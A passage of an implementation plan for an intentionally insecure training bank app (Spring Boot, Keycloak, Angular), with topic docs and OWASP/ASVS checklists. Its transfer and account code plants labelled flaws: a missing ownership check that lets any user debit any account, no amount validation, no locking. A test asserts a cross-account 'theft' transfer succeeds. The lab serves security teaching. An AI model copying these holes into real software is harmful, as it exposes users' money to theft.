     */
    public Account findById(Long accountId, String callerUsername) {
        return accountRepository.findById(accountId)
                .orElseThrow(() -> new ResponseStatusException(HttpStatus.NOT_FOUND, "Account not found"));
    }
}
```

- [ ] **Step 8: Run the test to verify it passes**

```powershell
.\scripts\mvn.ps1 backend test -Dtest=AccountServiceTest
```

Expected: `Tests run: 2, Failures: 0, Errors: 0`

- [ ] **Step 9: Write the three DTOs**

`backend/src/main/java/local/bank/web/dto/AccountDto.java`:

```java
package local.bank.web.dto;

import local.bank.domain.Account;

import java.math.BigDecimal;

public record AccountDto(Long id, String iban, BigDecimal balance) {

    public static AccountDto from(Account account) {
        return new AccountDto(account.getId(), account.getIban(), account.getBalance());
    }
}
```

`backend/src/main/java/local/bank/web/dto/TransactionDto.java`:

```java
package local.bank.web.dto;

import local.bank.domain.BankTransaction;

import java.math.BigDecimal;
import java.time.Instant;

public record TransactionDto(Long id, BigDecimal amount, String description,
                             String direction, Instant createdAt) {

    public static TransactionDto from(BankTransaction transaction, Long viewedFromAccountId) {
        String direction = transaction.getFromAccountId().equals(viewedFromAccountId) ? "DEBIT" : "CREDIT";
        return new TransactionDto(transaction.getId(), transaction.getAmount(),
                transaction.getDescription(), direction, transaction.getCreatedAt());
    }
}
```

`backend/src/main/java/local/bank/web/dto/AccountDetailDto.java`:

```java
package local.bank.web.dto;

import java.math.BigDecimal;
import java.util.List;

public record AccountDetailDto(Long id, String iban, BigDecimal balance,
                               String ownerUsername, List<TransactionDto> transactions) {
}
```

- [ ] **Step 10: Write `backend/src/main/java/local/bank/web/AccountController.java`**

```java
package local.bank.web;

import local.bank.domain.Account;
import local.bank.repository.BankTransactionRepository;
import local.bank.service.AccountService;
import local.bank.web.dto.AccountDetailDto;
import local.bank.web.dto.AccountDto;
import local.bank.web.dto.TransactionDto;
import org.springframework.security.core.annotation.AuthenticationPrincipal;
import org.springframework.security.oauth2.jwt.Jwt;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.PathVariable;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;

import java.util.List;

@RestController
@RequestMapping("/api/accounts")
public class AccountController {

    private final AccountService accountService;
    private final BankTransactionRepository transactionRepository;

    public AccountController(AccountService accountService,
                             BankTransactionRepository transactionRepository) {
        this.accountService = accountService;
        this.transactionRepository = transactionRepository;
    }

    @GetMapping
    public List<AccountDto> myAccounts(@AuthenticationPrincipal Jwt jwt) {
        String username = jwt.getClaimAsString("preferred_username");
        return accountService.findOwnedBy(username).stream()
                .map(AccountDto::from)
                .toList();
    }

    @GetMapping("/{id}")
    public AccountDetailDto accountDetail(@PathVariable Long id,
                                          @AuthenticationPrincipal Jwt jwt) {
        String username = jwt.getClaimAsString("preferred_username");
        Account account = accountService.findById(id, username);

        List<TransactionDto> transactions =
                transactionRepository.findByFromAccountIdOrToAccountIdOrderByCreatedAtDesc(id, id)
                        .stream()
                        .map(transaction -> TransactionDto.from(transaction, id))
                        .toList();

        return new AccountDetailDto(account.getId(), account.getIban(), account.getBalance(),
                account.getOwner().getUsername(), transactions);
    }
}
```

- [ ] **Step 11: Rebuild and verify both endpoints**

```powershell
docker compose up -d --build backend
$body = @{ client_id='bank-frontend'; grant_type='password'; username='alice'; password='password' }
$token = (Invoke-RestMethod -Method Post -Uri http://localhost:8080/realms/bank/protocol/openid-connect/token -Body $body).access_token
$h = @{ Authorization = "Bearer $token" }
Invoke-RestMethod http://localhost:8081/api/accounts -Headers $h
Invoke-RestMethod http://localhost:8081/api/accounts/1001 -Headers $h
```

Expected: the list shows one account, id `1001`, balance `5000.00`. The detail call shows `ownerUsername : alice` and an empty `transactions` list.

- [ ] **Step 12: Commit**

```powershell
git add backend
git commit -m "feat: add account domain, repositories and read endpoints"
```

---

## Task 6: Transfers

**Files:**
- Create: `backend/src/main/java/local/bank/service/TransferService.java`, `web/TransferController.java`, `web/dto/TransferRequest.java`
- Test: `backend/src/test/java/local/bank/service/TransferServiceTest.java`

**Interfaces:**
- Consumes: `AccountRepository`, `BankTransactionRepository` from Task 5.
- Produces:
  - `TransferService.transfer(Long fromAccountId, Long toAccountId, BigDecimal amount, String description, String callerUsername) : void` — **no ownership check on `fromAccountId` in topic 01**; Task 12 adds it.
  - `POST /api/transfers` with body `{ "fromAccountId", "toAccountId", "amount", "description" }` → `204 No Content`.

- [ ] **Step 1: Write the failing test `backend/src/test/java/local/bank/service/TransferServiceTest.java`**

The second test again pins the planted flaw so topic 02 can visibly remove it.

```java
package local.bank.service;

import local.bank.domain.Account;
import local.bank.repository.AccountRepository;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.annotation.DirtiesContext;
import org.springframework.test.context.ActiveProfiles;

import java.math.BigDecimal;

import static org.assertj.core.api.Assertions.assertThat;

@SpringBootTest
@ActiveProfiles("test")
@DirtiesContext(classMode = DirtiesContext.ClassMode.AFTER_EACH_TEST_METHOD)
class TransferServiceTest {

    @Autowired
    TransferService transferService;

    @Autowired
    AccountRepository accountRepository;

    @Test
    void movesMoneyBetweenAccounts() {
        transferService.transfer(1001L, 2002L, new BigDecimal("50.00"), "rent", "alice");

        Account alice = accountRepository.findById(1001L).orElseThrow();
        Account bob = accountRepository.findById(2002L).orElseThrow();

        assertThat(alice.getBalance()).isEqualByComparingTo("4950.00");
        assertThat(bob.getBalance()).isEqualByComparingTo("3050.00");
    }

    // TOPIC 01: documents the planted flaw. Topic 02 replaces this test.
    @Test
    void allowsTransferFromAnAccountTheCallerDoesNotOwn() {
        transferService.transfer(2002L, 1001L, new BigDecimal("100.00"), "theft", "alice");

        Account bob = accountRepository.findById(2002L).orElseThrow();

        assertThat(bob.getBalance()).isEqualByComparingTo("2900.00");
    }
}
```

- [ ] **Step 2: Run the test to verify it fails**

```powershell
.\scripts\mvn.ps1 backend test -Dtest=TransferServiceTest
```

Expected: `BUILD FAILURE` — `cannot find symbol: class TransferService`.

- [ ] **Step 3: Write `backend/src/main/java/local/bank/service/TransferService.java`**

```java
package local.bank.service;

import local.bank.domain.Account;
import local.bank.domain.BankTransaction;
import local.bank.repository.AccountRepository;
import local.bank.repository.BankTransactionRepository;
import org.springframework.http.HttpStatus;
import org.springframework.stereotype.Service;
import org.springframework.transaction.annotation.Transactional;
import org.springframework.web.server.ResponseStatusException;

import java.math.BigDecimal;
import java.time.Instant;

@Service
public class TransferService {

    private final AccountRepository accountRepository;
    private final BankTransactionRepository transactionRepository;

    public TransferService(AccountRepository accountRepository,
                           BankTransactionRepository transactionRepository) {
        this.accountRepository = accountRepository;
        this.transactionRepository = transactionRepository;
    }

    /**
     * TOPIC 02 (A01 Broken Access Control): {@code callerUsername} is ignored, so any
     * authenticated user can debit any account.
     * TOPIC 05 (A04 Insecure Design): no amount validation and no locking, so negative
     * amounts and concurrent transfers both misbehave.
     */
    @Transactional
    public void transfer(Long fromAccountId, Long toAccountId, BigDecimal amount,
                         String description, String callerUsername) {
        Account from = accountRepository.findById(fromAccountId)
                .orElseThrow(() -> new ResponseStatusException(HttpStatus.NOT_FOUND, "Source account not found"));
        Account to = accountRepository.findById(toAccountId)
                .orElseThrow(() -> new ResponseStatusException(HttpStatus.NOT_FOUND, "Target account not found"));

        from.setBalance(from.getBalance().subtract(amount));
        to.setBalance(to.getBalance().add(amount));
        accountRepository.save(from);
        accountRepository.save(to);

        transactionRepository.save(
                new BankTransaction(fromAccountId, toAccountId, amount, description, Instant.now()));
    }
}
```

- [ ] **Step 4: Run the test to verify it passes**

```powershell
.\scripts\mvn.ps1 backend test -Dtest=TransferServiceTest
```

Expected: `Tests run: 2, Failures: 0, Errors: 0`

- [ ] **Step 5: Write `backend/src/main/java/local/bank/web/dto/TransferRequest.java`**

```java
package local.bank.web.dto;

import jakarta.validation.constraints.NotNull;

import java.math.BigDecimal;

public record TransferRequest(
        @NotNull Long fromAccountId,
        @NotNull Long toAccountId,
        @NotNull BigDecimal amount,
        String description) {
}
```

- [ ] **Step 6: Write `backend/src/main/java/local/bank/web/TransferController.java`**

```java
package local.bank.web;

import jakarta.validation.Valid;
import local.bank.service.TransferService;
import local.bank.web.dto.TransferRequest;
import org.springframework.http.HttpStatus;
import org.springframework.security.core.annotation.AuthenticationPrincipal;
import org.springframework.security.oauth2.jwt.Jwt;
import org.springframework.web.bind.annotation.PostMapping;
import org.springframework.web.bind.annotation.RequestBody;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.ResponseStatus;
import org.springframework.web.bind.annotation.RestController;

@RestController
@RequestMapping("/api/transfers")
public class TransferController {

    private final TransferService transferService;

    public TransferController(TransferService transferService) {
        this.transferService = transferService;
    }

    @PostMapping
    @ResponseStatus(HttpStatus.NO_CONTENT)
    public void transfer(@Valid @RequestBody TransferRequest request,
                         @AuthenticationPrincipal Jwt jwt) {
        String username = jwt.getClaimAsString("preferred_username");
        transferService.transfer(request.fromAccountId(), request.toAccountId(),
                request.amount(), request.description(), username);
    }
}
```

- [ ] **Step 7: Rebuild and verify a transfer end to end**

```powershell
docker compose up -d --build backend
$body = @{ client_id='bank-frontend'; grant_type='password'; username='alice'; password='password' }
$token = (Invoke-RestMethod -Method Post -Uri http://localhost:8080/realms/bank/protocol/openid-connect/token -Body $body).access_token
$h = @{ Authorization = "Bearer $token"; 'Content-Type' = 'application/json' }
$transfer = '{"fromAccountId":1001,"toAccountId":2002,"amount":50.00,"description":"rent"}'
Invoke-RestMethod -Method Post http://localhost:8081/api/transfers -Headers $h -Body $transfer
Invoke-RestMethod http://localhost:8081/api/accounts/1001 -Headers $h
```

Expected: the POST returns nothing (204), then account 1001 shows `balance : 4950.00` and one `DEBIT` transaction.

- [ ] **Step 8: Commit**

```powershell
git add backend
git commit -m "feat: add transfer endpoint"
```

---

## Task 7: Angular application — login and account list

**Files:**
- Create: `frontend/` (via Angular CLI), `frontend/src/app/auth/keycloak.ts`, `frontend/src/app/auth/token.interceptor.ts`, `frontend/src/app/accounts/account.service.ts`, `frontend/src/app/accounts/accounts.component.ts`
- Modify: `frontend/src/main.ts`, `frontend/src/app/app.config.ts`, `frontend/src/app/app.component.ts`

**Interfaces:**
- Consumes: `GET /api/accounts` from Task 5; the `bank-frontend` Keycloak client from Task 3.
- Produces: exported `keycloak` singleton (`frontend/src/app/auth/keycloak.ts`) with `keycloak.token`, `keycloak.tokenParsed`, `keycloak.logout()`. `AccountService.list() : Observable<Account[]>` and `AccountService.transfer(req)` (added in Task 8). Interface `Account { id: number; iban: string; balance: number }`.

We use `keycloak-js` directly rather than a wrapper library: it is about forty
lines, it does not break between Angular major versions, and you can see the
OIDC flow instead of it happening behind an abstraction.

- [ ] **Step 1: Generate the Angular project**

```powershell
npx --yes @angular/cli@19 new frontend --routing=false --style=css --ssr=false --skip-git
cd frontend
npm install keycloak-js@26
cd ..
```

Expected: `frontend/` exists with `package.json`, and `keycloak-js` appears in its dependencies.

- [ ] **Step 2: Write `frontend/src/app/auth/keycloak.ts`**

```ts
import Keycloak from 'keycloak-js';

export const keycloak = new Keycloak({
  url: 'http://localhost:8080',
  realm: 'bank',
  clientId: 'bank-frontend',
});

/** Starts the OIDC login flow and resolves once a token is held. */
export function initKeycloak(): Promise<boolean> {
  return keycloak.init({
    onLoad: 'login-required',
    pkceMethod: 'S256',
    checkLoginIframe: false,
  });
}

export function currentUsername(): string {
  return (keycloak.tokenParsed as { preferred_username?: string })?.preferred_username ?? '';
}
```

- [ ] **Step 3: Write `frontend/src/app/auth/token.interceptor.ts`**

```ts
import { HttpInterceptorFn } from '@angular/common/http';
import { from, switchMap } from 'rxjs';
import { keycloak } from './keycloak';

/**
 * Attaches the bearer token to every /api call, refreshing it first if it expires
 * within 30 seconds.
 */
export const tokenInterceptor: HttpInterceptorFn = (req, next) => {
  if (!req.url.includes('/api/')) {
    return next(req);
  }

  return from(keycloak.updateToken(30).catch(() => false)).pipe(
    switchMap(() =>
      next(
        req.clone({
          setHeaders: { Authorization: `Bearer ${keycloak.token}` },
        }),
      ),
    ),
  );
};
```

- [ ] **Step 4: Replace `frontend/src/app/app.config.ts`**

```ts
import { ApplicationConfig } from '@angular/core';
import { provideHttpClient, withInterceptors } from '@angular/common/http';
import { tokenInterceptor } from './auth/token.interceptor';

export const appConfig: ApplicationConfig = {
  providers: [provideHttpClient(withInterceptors([tokenInterceptor]))],
};
```

- [ ] **Step 5: Replace `frontend/src/main.ts`**

Keycloak must hold a token before Angular bootstraps, otherwise the first HTTP
call races the login redirect.

```ts
import { bootstrapApplication } from '@angular/platform-browser';
import { appConfig } from './app/app.config';
import { AppComponent } from './app/app.component';
import { initKeycloak } from './app/auth/keycloak';

initKeycloak()
  .then((authenticated) => {
    if (!authenticated) {
      console.error('Keycloak did not authenticate the user');
      return;
    }
    return bootstrapApplication(AppComponent, appConfig);
  })
  .catch((err) => console.error('Keycloak init failed', err));
```

- [ ] **Step 6: Write `frontend/src/app/accounts/account.service.ts`**

```ts
import { HttpClient } from '@angular/common/http';
import { Injectable, inject } from '@angular/core';
import { Observable } from 'rxjs';

export interface Account {
  id: number;
  iban: string;
  balance: number;
}

export interface TransferRequest {
  fromAccountId: number;
  toAccountId: number;
  amount: number;
  description: string;
}

const API = 'http://localhost:8081/api';

@Injectable({ providedIn: 'root' })
export class AccountService {
  private http = inject(HttpClient);

  list(): Observable<Account[]> {
    return this.http.get<Account[]>(`${API}/accounts`);
  }

  transfer(request: TransferRequest): Observable<void> {
    return this.http.post<void>(`${API}/transfers`, request);
  }
}
```

- [ ] **Step 7: Write `frontend/src/app/accounts/accounts.component.ts`**

```ts
import { Component, inject, signal, OnInit } from '@angular/core';
import { CommonModule } from '@angular/common';
import { Account, AccountService } from './account.service';

@Component({
  selector: 'app-accounts',
  standalone: true,
  imports: [CommonModule],
  template: `
    <h2>My accounts</h2>
    <p *ngIf="error()" style="color: crimson">{{ error() }}</p>
    <table *ngIf="accounts().length">
      <tr><th>Id</th><th>IBAN</th><th>Balance</th></tr>
      <tr *ngFor="let a of accounts()">
        <td>{{ a.id }}</td>
        <td>{{ a.iban }}</td>
        <td>{{ a.balance | number: '1.2-2' }} &euro;</td>
      </tr>
    </table>
  `,
})
export class AccountsComponent implements OnInit {
  private accountService = inject(AccountService);

  accounts = signal<Account[]>([]);
  error = signal('');

  ngOnInit(): void {
    this.accountService.list().subscribe({
      next: (accounts) => this.accounts.set(accounts),
      error: (err) => this.error.set(`Could not load accounts: ${err.status}`),
    });
  }
}
```

- [ ] **Step 8: Replace `frontend/src/app/app.component.ts`**

Delete `frontend/src/app/app.component.html` and `app.component.css` first if the
CLI generated them — this component is inline.

```ts
import { Component } from '@angular/core';
import { AccountsComponent } from './accounts/accounts.component';
import { currentUsername, keycloak } from './auth/keycloak';

@Component({
  selector: 'app-root',
  standalone: true,
  imports: [AccountsComponent],
  template: `
    <header style="display:flex;justify-content:space-between;align-items:center">
      <h1>Demo Bank <small style="color:crimson">(intentionally insecure)</small></h1>
      <div>
        Signed in as <strong>{{ username }}</strong>
        <button (click)="logout()">Log out</button>
      </div>
    </header>
    <app-accounts />
  `,
})
export class AppComponent {
  username = currentUsername();

  logout(): void {
    keycloak.logout({ redirectUri: 'http://localhost:4200' });
  }
}
```

- [ ] **Step 9: Run it and verify login plus account list**

```powershell
cd frontend
npm start
```

Open http://localhost:4200. Expected: an immediate redirect to Keycloak, log in as `alice` / `password`, land back on the app showing "Signed in as alice" and one row — account `1001`, balance `5000.00 €` (or `4950.00` if you ran the Task 6 transfer). Leave `npm start` running; press `Ctrl+C` when done.

- [ ] **Step 10: Commit**

```powershell
cd ..
git add frontend
git commit -m "feat: add angular client with keycloak login and account list"
```

---

## Task 8: Angular transfer form

**Files:**
- Create: `frontend/src/app/transfer/transfer.component.ts`
- Modify: `frontend/src/app/app.component.ts`

**Interfaces:**
- Consumes: `AccountService.transfer()` from Task 7; `POST /api/transfers` from Task 6.
- Produces: `<app-transfer (completed)="...">` — emits `completed` after a successful transfer so the parent can refresh balances.

- [ ] **Step 1: Write `frontend/src/app/transfer/transfer.component.ts`**

```ts
import { Component, EventEmitter, Output, inject, signal } from '@angular/core';
import { CommonModule } from '@angular/common';
import { FormsModule } from '@angular/forms';
import { AccountService } from '../accounts/account.service';

@Component({
  selector: 'app-transfer',
  standalone: true,
  imports: [CommonModule, FormsModule],
  template: `
    <h2>Transfer money</h2>
    <form (ngSubmit)="submit()">
      <label>From account <input type="number" [(ngModel)]="fromAccountId" name="from" required /></label>
      <label>To account <input type="number" [(ngModel)]="toAccountId" name="to" required /></label>
      <label>Amount <input type="number" step="0.01" [(ngModel)]="amount" name="amount" required /></label>
      <label>Description <input type="text" [(ngModel)]="description" name="description" /></label>
      <button type="submit">Send</button>
    </form>
    <p *ngIf="status()" [style.color]="status().startsWith('Error') ? 'crimson' : 'green'">{{ status() }}</p>
  `,
  styles: [`form { display: grid; gap: .5rem; max-width: 22rem } label { display: grid }`],
})
export class TransferComponent {
  private accountService = inject(AccountService);

  @Output() completed = new EventEmitter<void>();

  fromAccountId = 1001;
  toAccountId = 2002;
  amount = 10;
  description = '';
  status = signal('');

  submit(): void {
    this.status.set('');
    this.accountService
      .transfer({
        fromAccountId: this.fromAccountId,
        toAccountId: this.toAccountId,
        amount: this.amount,
        description: this.description,
      })
      .subscribe({
        next: () => {
          this.status.set('Transfer sent');
          this.completed.emit();
        },
        error: (err) => this.status.set(`Error: ${err.status} ${err.statusText}`),
      });
  }
}
```

- [ ] **Step 2: Make the account list refreshable**

In `frontend/src/app/accounts/accounts.component.ts`, extract the loading logic
so the parent can call it again. Replace the class body with:

```ts
export class AccountsComponent implements OnInit {
  private accountService = inject(AccountService);

  accounts = signal<Account[]>([]);
  error = signal('');

  ngOnInit(): void {
    this.reload();
  }

  reload(): void {
    this.accountService.list().subscribe({
      next: (accounts) => this.accounts.set(accounts),
      error: (err) => this.error.set(`Could not load accounts: ${err.status}`),
    });
  }
}
```

- [ ] **Step 3: Wire the form into `frontend/src/app/app.component.ts`**

```ts
import { Component, ViewChild } from '@angular/core';
import { AccountsComponent } from './accounts/accounts.component';
import { TransferComponent } from './transfer/transfer.component';
import { currentUsername, keycloak } from './auth/keycloak';

@Component({
  selector: 'app-root',
  standalone: true,
  imports: [AccountsComponent, TransferComponent],
  template: `
    <header style="display:flex;justify-content:space-between;align-items:center">
      <h1>Demo Bank <small style="color:crimson">(intentionally insecure)</small></h1>
      <div>
        Signed in as <strong>{{ username }}</strong>
        <button (click)="logout()">Log out</button>
      </div>
    </header>
    <app-accounts #accountList />
    <app-transfer (completed)="accountList.reload()" />
  `,
})
export class AppComponent {
  @ViewChild('accountList') accountList!: AccountsComponent;

  username = currentUsername();

  logout(): void {
    keycloak.logout({ redirectUri: 'http://localhost:4200' });
  }
}
```

- [ ] **Step 4: Verify the full user journey**

```powershell
cd frontend
npm start
```

Open http://localhost:4200, log in as alice, transfer `50` from `1001` to `2002`. Expected: "Transfer sent" in green and the balance row drops by 50 without a page reload. Stop the server with `Ctrl+C`.

- [ ] **Step 5: Commit**

```powershell
cd ..
git add frontend
git commit -m "feat: add transfer form to angular client"
```

---

## Task 9: Containerise the frontend and add the smoke test

**Files:**
- Create: `frontend/Dockerfile`, `frontend/nginx.conf`, `frontend/.dockerignore`, `scripts/smoke.ps1`
- Modify: `docker-compose.yml` (add the `frontend` service)

**Interfaces:**
- Consumes: every service defined so far.
- Produces: `docker compose up -d --build` brings the entire stack up; `.\scripts\smoke.ps1` exits non-zero if any component is down. Every later topic starts by running the smoke test.

- [ ] **Step 1: Write `frontend/.dockerignore`**

```
node_modules
dist
.angular
```

- [ ] **Step 2: Write `frontend/nginx.conf`**

```nginx
server {
    listen 80;
    server_name localhost;
    root /usr/share/nginx/html;
    index index.html;

    # Angular is a single-page app: unknown paths must return index.html,
    # not 404, or the OIDC redirect back from Keycloak breaks.
    location / {
        try_files $uri $uri/ /index.html;
    }
}
```

- [ ] **Step 3: Write `frontend/Dockerfile`**

```dockerfile
FROM node:20-alpine AS build
WORKDIR /app
COPY package*.json ./
RUN npm ci
COPY . .
RUN npm run build

FROM nginx:1.27-alpine
COPY nginx.conf /etc/nginx/conf.d/default.conf
COPY --from=build /app/dist/frontend/browser /usr/share/nginx/html
EXPOSE 80
```

- [ ] **Step 4: Add the frontend service to `docker-compose.yml`**

Insert after the `backend` service, at the same indentation level:

```yaml
  frontend:
    build: ./frontend
    container_name: bank-frontend
    depends_on:
      - backend
    ports:
      - "4200:80"
```

- [ ] **Step 5: Write `scripts/smoke.ps1`**

```powershell
<#
.SYNOPSIS
  Proves the whole stack is up before you debug anything else.
.DESCRIPTION
  In a four-service stack, a failed "exploit" is usually a container that never
  started. Run this first, every time.
#>
$ErrorActionPreference = 'Continue'
$failures = 0

function Test-Endpoint {
    param([string]$Name, [string]$Url, [int]$Expected = 200)
    try {
        $response = Invoke-WebRequest -Uri $Url -UseBasicParsing -TimeoutSec 5
        if ($response.StatusCode -eq $Expected) {
            Write-Host "  OK    $Name" -ForegroundColor Green
        } else {
            Write-Host "  FAIL  $Name (got $($response.StatusCode), expected $Expected)" -ForegroundColor Red
            $script:failures++
        }
    } catch {
        Write-Host "  FAIL  $Name ($($_.Exception.Message))" -ForegroundColor Red
        $script:failures++
    }
}

Write-Host "Smoke test:"
Test-Endpoint -Name "Keycloak realm"  -Url "http://localhost:8080/realms/bank/.well-known/openid-configuration"
Test-Endpoint -Name "Backend health"  -Url "http://localhost:8081/actuator/health"
Test-Endpoint -Name "Frontend"        -Url "http://localhost:4200"

Write-Host "  ..    PostgreSQL"
docker compose exec -T postgres pg_isready -U bank -d bankdb | Out-Null
if ($LASTEXITCODE -eq 0) {
    Write-Host "  OK    PostgreSQL" -ForegroundColor Green
} else {
    Write-Host "  FAIL  PostgreSQL" -ForegroundColor Red
    $failures++
}

Write-Host "  ..    alice can obtain a token"
try {
    $body = @{ client_id = 'bank-frontend'; grant_type = 'password'; username = 'alice'; password = 'password' }
    $token = (Invoke-RestMethod -Method Post `
        -Uri http://localhost:8080/realms/bank/protocol/openid-connect/token `
        -Body $body -TimeoutSec 5).access_token
    $accounts = Invoke-RestMethod http://localhost:8081/api/accounts -Headers @{ Authorization = "Bearer $token" }
    if ($accounts.Count -ge 1) {
        Write-Host "  OK    alice sees $($accounts.Count) account(s)" -ForegroundColor Green
    } else {
        Write-Host "  FAIL  alice sees no accounts" -ForegroundColor Red
        $failures++
    }
} catch {
    Write-Host "  FAIL  token or accounts call ($($_.Exception.Message))" -ForegroundColor Red
    $failures++
}

if ($failures -gt 0) {
    Write-Host "`n$failures check(s) failed." -ForegroundColor Red
    exit 1
}
Write-Host "`nStack is healthy." -ForegroundColor Green
```

- [ ] **Step 6: Bring the whole stack up from scratch and smoke it**

```powershell
docker compose down -v
docker compose up -d --build
.\scripts\smoke.ps1
```

Expected: five `OK` lines and `Stack is healthy.` The `down -v` wipes volumes so this proves a clean clone works. Give the stack ~60 seconds after `up` before running the smoke test.

- [ ] **Step 7: Verify the containerised frontend**

Open http://localhost:4200 and log in as alice. Expected: same behaviour as `npm start`, now served by nginx.

- [ ] **Step 8: Commit**

```powershell
git add frontend/Dockerfile frontend/nginx.conf frontend/.dockerignore scripts/smoke.ps1 docker-compose.yml
git commit -m "feat: containerise frontend and add stack smoke test"
```

---

## Task 10: Topic 01 documentation, compliance skeletons, and merge

**Files:**
- Create: `docs/topics/01-base-app.md`, `docs/compliance/owasp-top10.md`, `docs/compliance/asvs-checklist.md`, `docs/compliance/iso27001-mapping.md`
- Modify: `README.md` (topic 01 status)
- Delete: `docs/topics/.gitkeep`, `docs/exploits/.gitkeep`, `docs/compliance/.gitkeep`

**Interfaces:**
- Consumes: everything built in topic 01.
- Produces: the three compliance matrices that every later topic updates. The ASVS table's four columns — `ID | Verdict | Evidence | Note` — are fixed from here on.

- [ ] **Step 1: Write `docs/topics/01-base-app.md`**

```markdown
# Topic 01 — Base application

**Branch:** `01-base-app`
**Vulnerability class:** none — this is scaffolding
**Status:** complete

## What this branch builds

A minimal retail-banking application: log in through Keycloak, see your accounts
and balances, transfer money between accounts. Four Docker services — PostgreSQL,
Keycloak, a Spring Boot resource server, and an Angular single-page app behind
nginx.

## Why it is built this way

Spring Boot never sees a password. Keycloak authenticates the user and issues a
JWT; the backend validates that JWT and reads the caller's identity from the
`preferred_username` claim. This is the standard OIDC resource-server pattern and
it is what topics 02 and 03 attack.

One configuration detail is worth remembering, because getting it wrong produces
a 401 with no useful message. Inside the Docker network the backend reaches
Keycloak at `keycloak:8080`, but the token the browser holds was issued with
`iss: http://localhost:8080/realms/bank`. So `application.yml` sets two separate
properties: `jwk-set-uri` (where to fetch signing keys — the internal address)
and `issuer-uri` (what the `iss` claim must equal — the external address).

## Deliberately insecure

This branch ships the application working, not hardened. The following flaws are
planted on purpose and are the raw material for later topics:

| Flaw | Where | Topic that fixes it |
|---|---|---|
| `GET /api/accounts/{id}` performs no ownership check | `AccountService.findById` | 02 |
| `POST /api/transfers` does not verify the caller owns the source account | `TransferService.transfer` | 02 |
| No validation that the transfer amount is positive | `TransferService.transfer` | 05 |
| No locking, so concurrent transfers race | `TransferService.transfer` | 05 |
| CORS allows every origin | `SecurityConfig.corsConfigurationSource` | 06 |
| Database and Keycloak admin credentials hardcoded | `docker-compose.yml` | 06 |
| The access token is kept in browser memory but the app has no CSP | frontend | 04 |

Two unit tests — `AccountServiceTest.findByIdReturnsAnyAccountRegardlessOfOwner`
and `TransferServiceTest.allowsTransferFromAnAccountTheCallerDoesNotOwn` —
deliberately assert the insecure behaviour. Topic 02 replaces them. Pinning the
flaw in a test means the fix shows up as an intentional change rather than an
accident.

## Running it

```powershell
docker compose up -d --build
.\scripts\smoke.ps1
```

Open http://localhost:4200 and log in as `alice` / `password`.

## Compliance impact

| Framework | Rows moved |
|---|---|
| OWASP Top 10 | none — baseline established |
| ASVS L1 | V2.1.1 (Keycloak enforces password policy), V3.1.1 (tokens are not placed in URLs) |
| ISO 27001 | A.8.5 partially — authentication is delegated to an identity provider |
```

- [ ] **Step 2: Write `docs/compliance/owasp-top10.md`**

```markdown
# OWASP Top 10 (2021) — coverage map

Rows marked "not covered" are honest gaps, not oversights. They will be filled by
the topic named in the roadmap.

| ID | Category | Covered by | Exploit PoC | Fix |
|---|---|---|---|---|
| A01 | Broken Access Control | `02-broken-access-control` | *pending* | *pending* |
| A02 | Cryptographic Failures | not covered | — | — |
| A03 | Injection | `04-injection-xss` | *pending* | *pending* |
| A04 | Insecure Design | `05-business-logic` | *pending* | *pending* |
| A05 | Security Misconfiguration | `06-secrets-and-config` | *pending* | *pending* |
| A06 | Vulnerable and Outdated Components | `07-vulnerable-dependencies` | *pending* | *pending* |
| A07 | Identification and Authentication Failures | `03-auth-jwt-flaws` | *pending* | *pending* |
| A08 | Software and Data Integrity Failures | not covered | — | — |
| A09 | Security Logging and Monitoring Failures | `08-logging-and-audit` | *pending* | *pending* |
| A10 | Server-Side Request Forgery | not covered | — | — |
```

- [ ] **Step 3: Write `docs/compliance/asvs-checklist.md`**

```markdown
# OWASP ASVS 4.0 Level 1 — checklist

**Scope:** the demo bank application in this repository. Level 1 is the target;
Level 2 is out of scope for a lab application and would produce hundreds of "n/a"
rows, which is exactly the compliance theatre that makes such documents
untrustworthy.

**The rule:** a verdict of `pass` requires a link to a test, a commit, or a
configuration file. No link, no pass.

**Verdicts:** `pass` — control implemented and evidenced. `fail` — control absent
or known broken. `n/a` — requirement does not apply to this application.

This checklist starts with the requirements touched by topics 01 and 02 and grows
as each topic lands. It is not yet the complete Level 1 set.

## V1 — Architecture

| ID | Requirement | Verdict | Evidence | Note |
|---|---|---|---|---|
| V1.2.1 | Application components run with unique, low-privilege accounts | fail | — | Every container runs as root; deferred to topic 06 |

## V2 — Authentication

| ID | Requirement | Verdict | Evidence | Note |
|---|---|---|---|---|
| V2.1.1 | Passwords are at least 12 characters | fail | `keycloak/realm.json` | Lab passwords are deliberately `password` |
| V2.1.7 | Passwords are checked against a breach corpus | n/a | — | Lab identities only, no real users |

## V3 — Session management

| ID | Requirement | Verdict | Evidence | Note |
|---|---|---|---|---|
| V3.1.1 | Session tokens never appear in URL parameters | pass | `frontend/src/app/auth/token.interceptor.ts` | Token travels only in the `Authorization` header |
| V3.3.1 | Logout invalidates the session | pass | `frontend/src/app/app.component.ts` | Delegated to Keycloak `logout()` |

## V4 — Access control

| ID | Requirement | Verdict | Evidence | Note |
|---|---|---|---|---|
| V4.1.1 | The application enforces access control on a trusted service layer | fail | `AccountService.findById` | Topic 02 |
| V4.1.2 | User and data attributes used for access control cannot be manipulated by the client | fail | `AccountController` | Account id is taken from the path with no ownership check; topic 02 |
| V4.1.3 | The principle of least privilege is enforced per function | fail | — | Topic 02 |
| V4.2.1 | Direct object references are verified against the caller's authorisation | fail | `AccountService.findById` | Textbook IDOR; topic 02 |

## V5 — Validation and encoding

| ID | Requirement | Verdict | Evidence | Note |
|---|---|---|---|---|
| V5.3.3 | Output encoding prevents cross-site scripting | fail | — | Topic 04 |

## V7 — Error handling and logging

| ID | Requirement | Verdict | Evidence | Note |
|---|---|---|---|---|
| V7.1.1 | The application does not log credentials or payment details | fail | — | No audit logging exists at all; topic 08 |
| V7.4.1 | A generic message is shown on unexpected errors | fail | — | Stack traces are exposed; topic 06 |

## V14 — Configuration

| ID | Requirement | Verdict | Evidence | Note |
|---|---|---|---|---|
| V14.2.1 | All components are up to date and free of known vulnerabilities | fail | — | No dependency scanning yet; topic 07 |
| V14.4.3 | A Content Security Policy is set | fail | `frontend/nginx.conf` | No CSP header; topic 04 |
